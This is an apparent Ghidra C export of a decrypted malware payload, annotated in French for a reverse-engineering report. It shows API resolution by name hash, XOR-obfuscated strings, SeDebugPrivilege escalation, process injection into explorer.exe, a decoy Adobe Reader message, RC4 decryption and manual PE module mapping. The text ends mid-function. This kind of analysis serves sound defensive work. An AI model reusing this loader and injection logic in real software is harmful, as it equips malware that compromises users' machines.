/*
 * payload_decomp_renomme.c
 * Copie de 401220_decomp.c (export C/C++ de Ghidra de payload.bin, charge déchiffrée de ocr.bin)
 * avec fonctions, données et pointeurs d'API renommés d'après le reverse engineering (rapport, section 6.4).
 * Cet export inclut DecoyThread (0x401220), créée à la main dans Ghidra.
 * L'original est conservé tel quel. Fichier texte de référence : non destiné à être compilé.
 *
 * Pointeurs d'API : DAT_0040eXXX -> pNomApi. Les noms ont été retrouvés en recalculant l'empreinte
 *   h = h * 0x19660d + 0x3c6ef35f + caractère   (puis XOR 0x8d51cb92)
 * sur une liste de noms d'exports connus de ntdll, kernel32 et advapi32. 19 empreintes sur 164 restent non résolues.
 * Modules : 0xa4137e37 = ntdll.dll, 0x98853a78 = kernel32.dll (même formule, en minuscules).
 * Chaînes : XOR avec la clé de 21 octets g_xorKey21 (0x40643c).
 */

typedef unsigned char   undefined;

typedef unsigned char    bool;
typedef unsigned char    byte;
typedef unsigned int    dword;
typedef unsigned long long    GUID;
typedef pointer32 ImageBaseOffset32;

typedef unsigned char    uchar;
typedef unsigned int    uint;
typedef unsigned char    undefined1;
typedef unsigned short    undefined2;
typedef unsigned int    undefined4;
typedef unsigned short    ushort;
typedef unsigned short    wchar16;
typedef unsigned short    word;
typedef struct CLIENT_ID CLIENT_ID, *PCLIENT_ID;

struct CLIENT_ID {
    void *UniqueProcess;
    void *UniqueThread;
};

typedef struct IMAGE_DOS_HEADER IMAGE_DOS_HEADER, *PIMAGE_DOS_HEADER;

struct IMAGE_DOS_HEADER {
    char e_magic[2]; // Magic number
    word e_cblp; // Bytes of last page
    word e_cp; // Pages in file
    word e_crlc; // Relocations
    word e_cparhdr; // Size of header in paragraphs
    word e_minalloc; // Minimum extra paragraphs needed
    word e_maxalloc; // Maximum extra paragraphs needed
    word e_ss; // Initial (relative) SS value
    word e_sp; // Initial SP value
    word e_csum; // Checksum
    word e_ip; // Initial IP value
    word e_cs; // Initial (relative) CS value
    word e_lfarlc; // File address of relocation table
    word e_ovno; // Overlay number
    word e_res[4][4]; // Reserved words
    word e_oemid; // OEM identifier (for e_oeminfo)
    word e_oeminfo; // OEM information; e_oemid specific
    word e_res2[10][10]; // Reserved words
    dword e_lfanew; // File address of new exe header
    byte e_program[64]; // Actual DOS program
};

typedef struct IMAGE_OPTIONAL_HEADER32 IMAGE_OPTIONAL_HEADER32, *PIMAGE_OPTIONAL_HEADER32;

typedef struct IMAGE_DATA_DIRECTORY IMAGE_DATA_DIRECTORY, *PIMAGE_DATA_DIRECTORY;

struct IMAGE_OPTIONAL_HEADER32 {
    word Magic;
    byte MajorLinkerVersion;
    byte MinorLinkerVersion;
    dword SizeOfCode;
    dword SizeOfInitializedData;
    dword SizeOfUninitializedData;
    ImageBaseOffset32 AddressOfEntryPoint;
    ImageBaseOffset32 BaseOfCode;
    ImageBaseOffset32 BaseOfData;
    pointer32 ImageBase;
    dword SectionAlignment;
    dword FileAlignment;
    word MajorOperatingSystemVersion;
    word MinorOperatingSystemVersion;
    word MajorImageVersion;
    word MinorImageVersion;
    word MajorSubsystemVersion;
    word MinorSubsystemVersion;
    dword Win32VersionValue;
    dword SizeOfImage;
    dword SizeOfHeaders;
    dword CheckSum;
    word Subsystem;
    word DllCharacteristics;
    dword SizeOfStackReserve;
    dword SizeOfStackCommit;
    dword SizeOfHeapReserve;
    dword SizeOfHeapCommit;
    dword LoaderFlags;
    dword NumberOfRvaAndSizes;
    struct IMAGE_DATA_DIRECTORY DataDirectory[16];
};

struct IMAGE_DATA_DIRECTORY {
    ImageBaseOffset32 VirtualAddress;
    dword Size;
};

typedef struct IMAGE_SECTION_HEADER IMAGE_SECTION_HEADER, *PIMAGE_SECTION_HEADER;

typedef union Misc Misc, *PMisc;

typedef enum SectionFlags {
    IMAGE_SCN_TYPE_NO_PAD=8,
    IMAGE_SCN_RESERVED_0001=16,
    IMAGE_SCN_CNT_CODE=32,
    IMAGE_SCN_CNT_INITIALIZED_DATA=64,
    IMAGE_SCN_CNT_UNINITIALIZED_DATA=128,
    IMAGE_SCN_LNK_OTHER=256,
    IMAGE_SCN_LNK_INFO=512,
    IMAGE_SCN_RESERVED_0040=1024,
    IMAGE_SCN_LNK_REMOVE=2048,
    IMAGE_SCN_LNK_COMDAT=4096,
    IMAGE_SCN_GPREL=32768,
    IMAGE_SCN_MEM_16BIT=131072,
    IMAGE_SCN_MEM_PURGEABLE=131072,
    IMAGE_SCN_MEM_LOCKED=262144,
    IMAGE_SCN_MEM_PRELOAD=524288,
    IMAGE_SCN_ALIGN_1BYTES=1048576,
    IMAGE_SCN_ALIGN_2BYTES=2097152,
    IMAGE_SCN_ALIGN_4BYTES=3145728,
    IMAGE_SCN_ALIGN_8BYTES=4194304,
    IMAGE_SCN_ALIGN_16BYTES=5242880,
    IMAGE_SCN_ALIGN_32BYTES=6291456,
    IMAGE_SCN_ALIGN_64BYTES=7340032,
    IMAGE_SCN_ALIGN_128BYTES=8388608,
    IMAGE_SCN_ALIGN_256BYTES=9437184,
    IMAGE_SCN_ALIGN_512BYTES=10485760,
    IMAGE_SCN_ALIGN_1024BYTES=11534336,
    IMAGE_SCN_ALIGN_2048BYTES=12582912,
    IMAGE_SCN_ALIGN_4096BYTES=13631488,
    IMAGE_SCN_ALIGN_8192BYTES=14680064,
    IMAGE_SCN_LNK_NRELOC_OVFL=16777216,
    IMAGE_SCN_MEM_DISCARDABLE=33554432,
    IMAGE_SCN_MEM_NOT_CACHED=67108864,
    IMAGE_SCN_MEM_NOT_PAGED=134217728,
    IMAGE_SCN_MEM_SHARED=268435456,
    IMAGE_SCN_MEM_EXECUTE=536870912,
    IMAGE_SCN_MEM_READ=1073741824,
    IMAGE_SCN_MEM_WRITE=2147483648
} SectionFlags;

union Misc {
    dword PhysicalAddress;
    dword VirtualSize;
};

struct IMAGE_SECTION_HEADER {
    char Name[8];
    union Misc Misc;
    ImageBaseOffset32 VirtualAddress;
    dword SizeOfRawData;
    dword PointerToRawData;
    dword PointerToRelocations;
    dword PointerToLinenumbers;
    word NumberOfRelocations;
    word NumberOfLinenumbers;
    enum SectionFlags Characteristics;
};

typedef struct IMAGE_BASE_RELOCATION IMAGE_BASE_RELOCATION, *PIMAGE_BASE_RELOCATION;

struct IMAGE_BASE_RELOCATION {
    dword VirtualAddress;
    dword SizeOfBlock;
};

typedef struct IMAGE_FILE_HEADER IMAGE_FILE_HEADER, *PIMAGE_FILE_HEADER;

struct IMAGE_FILE_HEADER {
    word Machine; // 332
    word NumberOfSections;
    dword TimeDateStamp;
    dword PointerToSymbolTable;
    dword NumberOfSymbols;
    word SizeOfOptionalHeader;
    word Characteristics;
};

typedef struct IMAGE_NT_HEADERS32 IMAGE_NT_HEADERS32, *PIMAGE_NT_HEADERS32;

struct IMAGE_FILE_HEADER {
    word Machine; // 332
    word NumberOfSections;
    dword TimeDateStamp;
    dword PointerToSymbolTable;
    dword NumberOfSymbols;
    word SizeOfOptionalHeader;
    word Characteristics;
};

struct IMAGE_OPTIONAL_HEADER32 {
    word Magic;
    byte MajorLinkerVersion;
    byte MinorLinkerVersion;
    dword SizeOfCode;
    dword SizeOfInitializedData;
    dword SizeOfUninitializedData;
    ImageBaseOffset32 AddressOfEntryPoint;
    ImageBaseOffset32 BaseOfCode;
    ImageBaseOffset32 BaseOfData;
    pointer32 ImageBase;
    dword SectionAlignment;
    dword FileAlignment;
    word MajorOperatingSystemVersion;
    word MinorOperatingSystemVersion;
    word MajorImageVersion;
    word MinorImageVersion;
    word MajorSubsystemVersion;
    word MinorSubsystemVersion;
    dword Win32VersionValue;
    dword SizeOfImage;
    dword SizeOfHeaders;
    dword CheckSum;
    word Subsystem;
    word DllCharacteristics;
    dword SizeOfStackReserve;
    dword SizeOfStackCommit;
    dword SizeOfHeapReserve;
    dword SizeOfHeapCommit;
    dword LoaderFlags;
    dword NumberOfRvaAndSizes;
    struct IMAGE_DATA_DIRECTORY DataDirectory[16];
};

struct IMAGE_NT_HEADERS32 {
    char Signature[4];
    struct IMAGE_FILE_HEADER FileHeader;
    struct IMAGE_OPTIONAL_HEADER32 OptionalHeader;
};



undefined *pGetCurrentProcessId;
undefined *pOpenProcess;
undefined *pCloseHandle;
undefined *pGetProcessHeap;
undefined *pHeapFree;
undefined4 DAT_0040e668;
int g_pModuleBlob;
undefined4 DAT_0040e690;
undefined4 pNtClose;
undefined *pGetNativeSystemInfo;
undefined *pHeapAlloc;
undefined1 g_xorKey21;
undefined1 g_enc_SeDebugPrivilege;
undefined1 DAT_00406521;
undefined1 DAT_00406522;
undefined1 DAT_00406523;
undefined *pGetModuleFileNameW;
undefined *pwcslen;
undefined *p_snwprintf;
byte g_enc_user32;
byte DAT_00406485;
byte DAT_0040643d;
byte DAT_00406486;
byte DAT_0040643e;
byte DAT_0040643f;
byte DAT_00406487;
byte DAT_00406440;
byte DAT_00406488;
byte DAT_00406441;
byte DAT_00406489;
byte DAT_00406442;
byte DAT_0040648a;
byte DAT_00406443;
byte DAT_0040648b;
byte DAT_00406444;
byte DAT_0040648c;
byte DAT_00406445;
byte DAT_0040648d;
undefined *pLoadLibraryA;
undefined *pGetProcAddress;
undefined *pSleep;
undefined g_enc_MessageBoxW;
undefined1 g_enc_AdobeReader;
undefined1 DAT_0040659d;
undefined1 DAT_0040659e;
undefined1 DAT_0040659f;
undefined1 DAT_004065a0;
undefined1 DAT_004065a1;
undefined1 g_enc_decoyMessage;
undefined1 DAT_004065a9;
undefined1 DAT_004065aa;
undefined1 DAT_004065ab;
undefined4 g_moduleBlob;
int DAT_004069ec;
undefined DecoyThread;
undefined4 *g_pModuleBlob;
int g_moduleBlobSize;
undefined *pCreateThread;
undefined4 DAT_0040ea34;
undefined4 DAT_0040ea38;
undefined MainThread;
undefined *pWaitForMultipleObjects;
undefined *pExitProcess;
undefined1 DAT_0040ea30;
undefined1 DAT_0040ea31;
undefined1 g_rc4State;
undefined1 DAT_0040e931;
undefined1 DAT_0040e932;
undefined1 DAT_0040e933;
undefined *pRtlDecompressBuffer;
undefined4 g_pModuleBlob;
undefined *pmemcpy;
undefined *pIsWow64Process;
undefined *pVirtualAllocEx;
undefined *pVirtualAlloc;
undefined *pVirtualFreeEx;
undefined *pmemset;
undefined *pReadProcessMemory;
undefined *pWriteProcessMemory;
undefined *pVirtualProtectEx;
undefined *pVirtualFree;
undefined *pCreateFileW;
undefined *pReadFile;
undefined *pWriteFile;
undefined *DAT_0040e6bc;
undefined *pLdrGetDllHandle;
undefined *pRtlFreeUnicodeString;
undefined *pRtlInitAnsiString;
undefined *pLdrGetProcedureAddress;
undefined g_enc_advapi32;
undefined DAT_00406455;
undefined DAT_00406456;
undefined DAT_00406457;
undefined DAT_00406458;
undefined DAT_00406459;
void *ProcessEnvironmentBlock;
undefined *pOpenProcessToken;
undefined *pGetTokenInformation;
undefined *pGetLastError;
undefined *pGetCurrentThread;
undefined *pOpenThreadToken;
undefined *pGetCurrentProcess;
undefined *pLookupPrivilegeValueW;
undefined *pAdjustTokenPrivileges;
undefined *pGetLengthSid;
uint g_sidHash;
undefined *p_snprintf;
undefined g_enc_shell32;
undefined g_enc_SHGetFolderPathW;
undefined DAT_00406491;
undefined DAT_00406492;
undefined DAT_00406493;
undefined4 g_sidHash;
undefined1 g_enc_fmtInstallPath;
undefined *pGetTempPathW;
byte g_enc_fmtTempPath;
byte g_xorKey21;
byte DAT_004064d5;
byte DAT_004064d6;
byte DAT_004064d7;
byte DAT_004064d8;
byte DAT_004064d9;
undefined *pNtQuerySystemInformation;
undefined DAT_00406218;
undefined DAT_00406262;
undefined DAT_00406326;
undefined DAT_0040632d;
string s_@@@@AI@@@@LB@@@@@@@@ODS@@@DWC\@`_00406365;
undefined1 DAT_004063d7;
undefined1 DAT_004063ef;
undefined1 DAT_00406401;
undefined1 DAT_00406410;
undefined DAT_0040643a;
undefined DAT_00406000;
undefined DAT_0040604a;
undefined DAT_004060fd;
undefined DAT_00406104;
string s_@@@@AI@@@@LB@@@@@@@@ODS@@@DWC\@`_0040613c;
undefined1 DAT_004061ae;
undefined1 DAT_004061c6;
undefined1 DAT_004061d8;
undefined1 DAT_004061e7;
undefined DAT_00406211;

void InjectExplorer(void)

{
  ushort uVar1;
  int *piVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  undefined4 uVar6;
  ushort *puVar7;
  int *piVar8;
  
  piVar2 = (int *)GetProcessList();
  piVar8 = piVar2;
  do {
    do {
      do {
        if (piVar8 == (int *)0x0) goto LAB_004010a1;
        puVar7 = (ushort *)piVar8[0xf];
        iVar5 = piVar8[0x11];
        if (*piVar8 == 0) {
          piVar8 = (int *)0x0;
        }
        else {
          piVar8 = (int *)((int)piVar8 + *piVar8);
        }
        iVar3 = (*pGetCurrentProcessId)();
      } while ((iVar5 == iVar3) || (puVar7 == (ushort *)0x0));
      uVar1 = *puVar7;
      iVar3 = 0;
    } while (uVar1 == 0);
    do {
      if ((uVar1 < 0x41) || (0x5a < uVar1)) {
        uVar4 = (uint)uVar1;
      }
      else {
        uVar4 = uVar1 + 0x20;
      }
      puVar7 = puVar7 + 1;
      iVar3 = iVar3 * 0x19660d + 0x3c6ef35f + uVar4;
      uVar1 = *puVar7;
    } while (uVar1 != 0);
  } while ((iVar3 != -0x4ce95887 /* 0xB316A779 = hash("explorer.exe") */) || (iVar5 = (*pOpenProcess)(0x438,0,iVar5), iVar5 == 0));
  InjectProcess();
  (*pCloseHandle)(iVar5);
LAB_004010a1:
  uVar6 = (*pGetProcessHeap)(0,piVar2);
  (*pHeapFree)(uVar6);
  return;
}



undefined4 MainThread(void)

{
  undefined4 uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  short unaff_BX;
  ushort *puVar6;
  undefined8 uVar7;
  undefined1 local_2c [40];
  
  iVar2 = g_pModuleBlob;
  *(undefined4 *)(g_pModuleBlob + 0xc) = DAT_0040e668;
  *(undefined4 *)(iVar2 + 0x10) = DAT_0040e690;
  *(undefined4 *)(iVar2 + 0x14) = pNtClose;
  (*pGetNativeSystemInfo)(local_2c);
  if (unaff_BX == 9) {
    X64Stub1();
    uVar7 = X64Stub2();
    *(undefined8 *)(iVar2 + 0x18) = uVar7;
    uVar7 = X64Stub2();
    *(undefined8 *)(iVar2 + 0x20) = uVar7;
    uVar7 = X64Stub2();
    *(undefined8 *)(iVar2 + 0x28) = uVar7;
  }
  uVar1 = (*pGetProcessHeap)(8,0x22);
  iVar2 = (*pHeapAlloc)(uVar1);
  if (iVar2 == 0) {
    iVar2 = 0;
  }
  else {
    uVar5 = 0;
    uVar3 = 0;
    puVar6 = (ushort *)(iVar2 + 4);
    do {
      uVar4 = uVar3 + 1;
      puVar6[-2] = (ushort)(byte)((&g_xorKey21)[uVar3] ^ (&g_enc_SeDebugPrivilege)[uVar5]);
      if (0x14 < uVar4) {
        uVar4 = 0;
      }
      uVar3 = uVar4 + 1;
      puVar6[-1] = (ushort)(byte)((&g_xorKey21)[uVar4] ^ (&DAT_00406521)[uVar5]);
      if (0x14 < uVar3) {
        uVar3 = 0;
      }
      uVar4 = uVar3 + 1;
      *puVar6 = (ushort)(byte)((&g_xorKey21)[uVar3] ^ (&DAT_00406522)[uVar5]);
      if (0x14 < uVar4) {
        uVar4 = 0;
      }
      uVar3 = uVar4 + 1;
      puVar6[1] = (ushort)(byte)((&g_xorKey21)[uVar4] ^ (&DAT_00406523)[uVar5]);
      if (0x14 < uVar3) {
        uVar3 = 0;
      }
      uVar5 = uVar5 + 4;
      puVar6 = puVar6 + 4;
    } while (uVar5 < 0x10);
  }
  EnableSeDebugPrivilege();
  uVar1 = (*pGetProcessHeap)(0,iVar2);
  (*pHeapFree)(uVar1);
  InjectExplorer();
  Install();
  return 0;
}



undefined4 DecoyThread(void)

{
  byte *pbVar1;
  bool bVar2;
  undefined3 extraout_var;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  short *psVar7;
  short *psVar8;
  byte *pbVar9;
  code *pcVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  byte *pbVar14;
  byte *pbVar15;
  ushort *puVar16;
  undefined4 uVar17;
  undefined4 uStack_44c;
  undefined4 uStack_448;
  int iStack_444;
  undefined4 uStack_440;
  undefined4 uStack_43c;
  undefined4 uStack_438;
  
  bVar2 = BuildInstallPath();
  if (CONCAT31(extraout_var,bVar2) != 0) {
    iVar3 = (*pGetModuleFileNameW)();
    if ((iVar3 != 0) &&
       (iVar3 = WcsICmp((ushort *)((int)register0x00000010 + -0x41c)), iVar3 != 0)) {
      uStack_438 = 0x1a;
      uStack_43c = 8;
      uStack_440 = 0x40127f;
      uStack_440 = (*pGetProcessHeap)();
      iStack_444 = 0x401286;
      iVar3 = (*pHeapAlloc)();
      if (iVar3 != 0) {
        uVar13 = 0;
        uVar11 = 0;
        puVar16 = (ushort *)(iVar3 + 4);
        do {
          uVar12 = uVar11 + 1;
          puVar16[-2] = (ushort)((&g_xorKey21)[uVar11] ^ (&g_enc_AdobeReader)[uVar13]);
          if (0x14 < uVar12) {
            uVar12 = 0;
          }
          uVar11 = uVar12 + 1;
          puVar16[-1] = (ushort)((&g_xorKey21)[uVar12] ^ (&DAT_0040659d)[uVar13]);
          if (0x14 < uVar11) {
            uVar11 = 0;
          }
          uVar12 = uVar11 + 1;
          *puVar16 = (ushort)((&g_xorKey21)[uVar11] ^ (&DAT_0040659e)[uVar13]);
          if (0x14 < uVar12) {
            uVar12 = 0;
          }
          uVar11 = uVar12 + 1;
          puVar16[1] = (ushort)((&g_xorKey21)[uVar12] ^ (&DAT_0040659f)[uVar13]);
          if (0x14 < uVar11) {
            uVar11 = 0;
          }
          uVar12 = uVar11 + 1;
          puVar16[2] = (ushort)((&g_xorKey21)[uVar11] ^ (&DAT_004065a0)[uVar13]);
          if (0x14 < uVar12) {
            uVar12 = 0;
          }
          uVar11 = uVar12 + 1;
          puVar16[3] = (ushort)((&g_xorKey21)[uVar12] ^ (&DAT_004065a1)[uVar13]);
          if (0x14 < uVar11) {
            uVar11 = 0;
          }
          uVar13 = uVar13 + 6;
          puVar16 = puVar16 + 6;
        } while (uVar13 < 0xc);
      }
      iStack_444 = 0x18a;
      uStack_448 = 8;
      uStack_44c = 0x40136d;
      uStack_44c = (*pGetProcessHeap)();
      iVar3 = (*pHeapAlloc)();
      if (iVar3 == 0) {
        iVar3 = 0;
      }
      else {
        uVar13 = 0;
        uVar11 = 0;
        puVar16 = (ushort *)(iVar3 + 4);
        do {
          uVar12 = uVar11 + 1;
          puVar16[-2] = (ushort)((&g_xorKey21)[uVar11] ^ (&g_enc_decoyMessage)[uVar13]);
          if (0x14 < uVar12) {
            uVar12 = 0;
          }
          uVar11 = uVar12 + 1;
          puVar16[-1] = (ushort)((&g_xorKey21)[uVar12] ^ (&DAT_004065a9)[uVar13]);
          if (0x14 < uVar11) {
            uVar11 = 0;
          }
          uVar12 = uVar11 + 1;
          *puVar16 = (ushort)((&g_xorKey21)[uVar11] ^ (&DAT_004065aa)[uVar13]);
          if (0x14 < uVar12) {
            uVar12 = 0;
          }
          uVar11 = uVar12 + 1;
          puVar16[1] = (ushort)((&g_xorKey21)[uVar12] ^ (&DAT_004065ab)[uVar13]);
          if (0x14 < uVar11) {
            uVar11 = 0;
          }
          uVar13 = uVar13 + 4;
          puVar16 = puVar16 + 4;
        } while (uVar13 < 0xc4);
      }
      uVar4 = (*pGetProcessHeap)(8,0x28c);
      iVar5 = (*pHeapAlloc)(uVar4);
      if (iVar5 != 0) {
        iStack_444 = iVar5;
        (*pGetModuleFileNameW)(0,&uStack_440,0x104);
        iVar6 = (*pwcslen)(&uStack_44c);
        psVar7 = (short *)((int)&uStack_44c + iVar6 * 2);
        if (&uStack_44c < psVar7) {
          do {
            if ((*psVar7 == 0x5c) || (*psVar7 == 0x2f)) {
              psVar7 = psVar7 + 1;
              break;
            }
            psVar7 = psVar7 + -1;
          } while (&uStack_44c < psVar7);
        }
        psVar8 = psVar7;
        if (*psVar7 != 0) {
          iVar6 = 0;
          do {
            if (*psVar8 == 0x2e) goto LAB_004014df;
            if (0x3f < iVar6) break;
            psVar8 = psVar8 + 1;
            iVar6 = iVar6 + 2;
          } while (*psVar8 != 0);
        }
        if (*psVar8 != 0x2e) {
          if (*psVar8 != 0) {
            psVar8 = psVar8 + 1;
            *psVar8 = 0x2e;
          }
          if (*psVar8 != 0) {
            psVar8[1] = 0x2e;
            psVar8 = psVar8 + 2;
            *psVar8 = 0x2e;
          }
        }
LAB_004014df:
        *psVar8 = 0;
        (*p_snwprintf)(iVar5,0x1c8,iVar3,psVar7);
        iVar3 = 0xb;
        uVar4 = (*pGetProcessHeap)(8,0xb);
        pbVar9 = (byte *)(*pHeapAlloc)(uVar4);
        pbVar15 = (byte *)0x0;
        if (pbVar9 != (byte *)0x0) {
          *pbVar9 = g_enc_user32 ^ g_xorKey21;
          pbVar9[1] = DAT_00406485 ^ DAT_0040643d;
          pbVar9[2] = DAT_00406486 ^ DAT_0040643e;
          pbVar9[3] = DAT_0040643f ^ DAT_00406487;
          pbVar9[4] = DAT_00406440 ^ DAT_00406488;
          pbVar9[5] = DAT_00406441 ^ DAT_00406489;
          pbVar9[6] = DAT_00406442 ^ DAT_0040648a;
          pbVar9[7] = DAT_00406443 ^ DAT_0040648b;
          pbVar9[8] = DAT_00406444 ^ DAT_0040648c;
          pbVar9[9] = DAT_00406445 ^ DAT_0040648d;
          pbVar15 = pbVar9;
        }
        uVar17 = 0xc;
        uVar4 = (*pGetProcessHeap)(8,0xc);
        pbVar9 = (byte *)(*pHeapAlloc)(uVar4);
        if (pbVar9 == (byte *)0x0) {
          pbVar9 = (byte *)0x0;
        }
        else {
          uVar11 = 0;
          iVar5 = 0xb;
          pbVar14 = pbVar9;
          do {
            pbVar1 = &g_xorKey21 + uVar11;
            uVar11 = uVar11 + 1;
            *pbVar14 = pbVar14[(int)&g_enc_MessageBoxW - (int)pbVar9] ^ *pbVar1;
            if (0x14 < uVar11) {
              uVar11 = 0;
            }
            pbVar14 = pbVar14 + 1;
            iVar5 = iVar5 + -1;
          } while (iVar5 != 0);
          iVar5 = iVar3;
        }
        iVar3 = (*pLoadLibraryA)(pbVar15);
        if ((iVar3 != 0) &&
           (pcVar10 = (code *)(*pGetProcAddress)(iVar3,pbVar9), pcVar10 != (code *)0x0)) {
          (*pSleep)(0x230);
          (*pcVar10)(0,iVar5,uVar17,0x40);
        }
        uVar4 = (*pGetProcessHeap)(0,pbVar15);
        (*pHeapFree)(uVar4);
      }
    }
  }
  return 0;
}



void entry(void)

{
  bool bVar1;
  int iVar2;
  undefined3 extraout_var;
  undefined4 uStack_38;
  code *pcStack_34;
  undefined4 uStack_30;
  undefined4 uStack_2c;
  undefined4 uStack_28;
  undefined4 uStack_24;
  undefined4 uStack_20;
  code *pcStack_1c;
  
  iVar2 = GetModuleByHash();
  if (iVar2 != 0) {
    pcStack_1c = (code *)0x401679;
    ResolveApiByHash(0x406718,0x24,0x40e660);
    iVar2 = GetModuleByHash();
    if (iVar2 != 0) {
      pcStack_1c = (code *)0x4016a1;
      ResolveApiByHash(0x4067a8,99,0x40e7a0);
      bVar1 = LoadAdvapi32();
      if (CONCAT31(extraout_var,bVar1) != 0) {
        g_moduleBlobSize = g_moduleBlob + 0x70 + DAT_004069ec;
        g_pModuleBlob = &g_moduleBlob;
        DeriveRc4Key();
        pcStack_1c = DecoyThread;
        uStack_20 = 0;
        uStack_24 = 0;
        uStack_28 = 0x4016ea;
        DAT_0040ea34 = (*pCreateThread)();
        uStack_28 = 0;
        uStack_2c = 0;
        uStack_30 = 0;
        pcStack_34 = MainThread;
        uStack_38 = 0;
        DAT_0040ea38 = (*pCreateThread)(0);
        uStack_38 = DAT_0040ea34;
        pcStack_34 = (code *)DAT_0040ea38;
        (*pWaitForMultipleObjects)(2,&uStack_38,1,0xffffffff);
        (*pCloseHandle)(DAT_0040ea34);
        (*pCloseHandle)(DAT_0040ea38);
        (*pExitProcess)(0);
      }
    }
  }
  return;
}



void __fastcall Rc4Init(undefined4 param_1,int param_2,uint param_3)

{
  byte bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  
  uVar3 = 0;
  DAT_0040ea30 = 1;
  DAT_0040ea31 = 0;
  uVar2 = 0;
  do {
    (&g_rc4State)[uVar2] = (char)uVar2;
    uVar2 = uVar2 + 1;
  } while (uVar2 < 0x100);
  uVar4 = 0;
  uVar2 = 0;
  do {
    bVar1 = (&g_rc4State)[uVar3];
    uVar4 = (uint)bVar1 + *(byte *)(uVar2 + param_2) + uVar4 & 0xff;
    (&g_rc4State)[uVar3] = (&g_rc4State)[uVar4];
    uVar2 = uVar2 + 1;
    (&g_rc4State)[uVar4] = bVar1;
    if (param_3 <= uVar2) {
      uVar2 = 0;
    }
    bVar1 = (&DAT_0040e931)[uVar3];
    uVar4 = (uint)bVar1 + *(byte *)(uVar2 + param_2) + uVar4 & 0xff;
    (&DAT_0040e931)[uVar3] = (&g_rc4State)[uVar4];
    uVar2 = uVar2 + 1;
    (&g_rc4State)[uVar4] = bVar1;
    if (param_3 <= uVar2) {
      uVar2 = 0;
    }
    bVar1 = (&DAT_0040e932)[uVar3];
    uVar4 = (uint)bVar1 + *(byte *)(uVar2 + param_2) + uVar4 & 0xff;
    (&DAT_0040e932)[uVar3] = (&g_rc4State)[uVar4];
    uVar2 = uVar2 + 1;
    (&g_rc4State)[uVar4] = bVar1;
    if (param_3 <= uVar2) {
      uVar2 = 0;
    }
    bVar1 = (&DAT_0040e933)[uVar3];
    uVar4 = (uint)bVar1 + *(byte *)(uVar2 + param_2) + uVar4 & 0xff;
    (&DAT_0040e933)[uVar3] = (&g_rc4State)[uVar4];
    uVar2 = uVar2 + 1;
    (&g_rc4State)[uVar4] = bVar1;
    if (param_3 <= uVar2) {
      uVar2 = 0;
    }
    uVar3 = uVar3 + 4;
  } while (uVar3 < 0x100);
  return;
}



void __cdecl Rc4Crypt(int param_1,uint param_2)

{
  byte bVar1;
  byte bVar2;
  uint uVar3;
  byte bVar4;
  byte bVar5;
  int unaff_ESI;
  
  bVar4 = *(byte *)(unaff_ESI + 0x101);
  uVar3 = 0;
  bVar5 = *(byte *)(unaff_ESI + 0x100);
  if (param_2 == 0) {
    *(byte *)(unaff_ESI + 0x100) = bVar5;
    *(byte *)(unaff_ESI + 0x101) = bVar4;
    return;
  }
  do {
    bVar1 = *(byte *)((uint)bVar5 + unaff_ESI);
    bVar4 = bVar4 + bVar1;
    bVar2 = *(byte *)((uint)bVar4 + unaff_ESI);
    *(byte *)((uint)bVar5 + unaff_ESI) = bVar2;
    *(byte *)((uint)bVar4 + unaff_ESI) = bVar1;
    *(byte *)(uVar3 + param_1) =
         *(byte *)(uVar3 + param_1) ^ *(byte *)(((uint)bVar2 + (uint)bVar1 & 0xff) + unaff_ESI);
    uVar3 = uVar3 + 1;
    bVar5 = bVar5 + 1;
  } while (uVar3 < param_2);
  *(byte *)(unaff_ESI + 0x100) = bVar5;
  *(byte *)(unaff_ESI + 0x101) = bVar4;
  return;
}



undefined4 DecompressModule(void)

{
  undefined4 *in_EAX;
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int unaff_ESI;
  
  uVar4 = *in_EAX;
  uVar1 = (*pGetProcessHeap)(8);
  iVar2 = (*pHeapAlloc)(uVar1);
  if (iVar2 != 0) {
    iVar3 = (*pRtlDecompressBuffer)(2,iVar2,uVar4,in_EAX + 2,unaff_ESI + -8);
    if (iVar3 == 0) {
      return 1;
    }
    uVar4 = (*pGetProcessHeap)(0,iVar2);
    (*pHeapFree)(uVar4);
  }
  return 0;
}



undefined4 PrepareModule(void)

{
  int iVar1;
  int unaff_EDI;
  
  iVar1 = DecompressModule();
  if (iVar1 == 0) {
    return 0;
  }
  *(uint *)(unaff_EDI + 0x14) =
       (g_moduleBlobSize + 0xfffU & 0xfffff000) +
       *(int *)(*(int *)(*(int *)(unaff_EDI + 4) + 0x3c) + 0x50 + *(int *)(unaff_EDI + 4));
  return 1;
}



void MapModule(void)

{
  int iVar1;
  int in_EAX;
  uint uVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  
  iVar1 = *(int *)(in_EAX + 0x10);
  (*pmemcpy)(iVar1,g_pModuleBlob,g_moduleBlobSize);
  *(undefined4 *)(iVar1 + 8) = *(undefined4 *)(in_EAX + 0x1c);
  if (*(int *)(in_EAX + 0x18) == 9) {
    uVar2 = g_moduleBlobSize + 0xfffU & 0xfffff000;
    uVar4 = uVar2 + *(uint *)(in_EAX + 8);
    iVar3 = *(int *)(in_EAX + 0xc) + (uint)CARRY4(uVar2,*(uint *)(in_EAX + 8));
    uVar2 = (g_moduleBlobSize + 0xfffU & 0xfffff000) + *(int *)(in_EAX + 0x10);
    iVar1 = *(int *)(in_EAX + 4);
    if (uVar4 == 0 && iVar3 == 0) {
      iVar3 = (int)uVar2 >> 0x1f;
      uVar4 = uVar2;
    }
    (*pmemcpy)(uVar2,iVar1,*(undefined4 *)(*(int *)(iVar1 + 0x3c) + 0x54 + iVar1));
    CopySections(uVar2);
    ApplyRelocs64(uVar2,uVar4,iVar3);
    return;
  }
  if (*(int *)(in_EAX + 0x18) == 0) {
    iVar1 = *(int *)(in_EAX + 4);
    uVar4 = g_moduleBlobSize + 0xfffU & 0xfffff000;
    iVar3 = *(int *)(in_EAX + 8) + uVar4;
    iVar5 = *(int *)(in_EAX + 0x10) + uVar4;
    if (iVar3 == 0) {
      iVar3 = iVar5;
    }
    (*pmemcpy)(iVar5,iVar1,*(undefined4 *)(*(int *)(iVar1 + 0x3c) + 0x54 + iVar1));
    CopySections(iVar5);
    ApplyRelocs32(iVar3);
  }
  return;
}



undefined4 AllocRemote32(void)

{
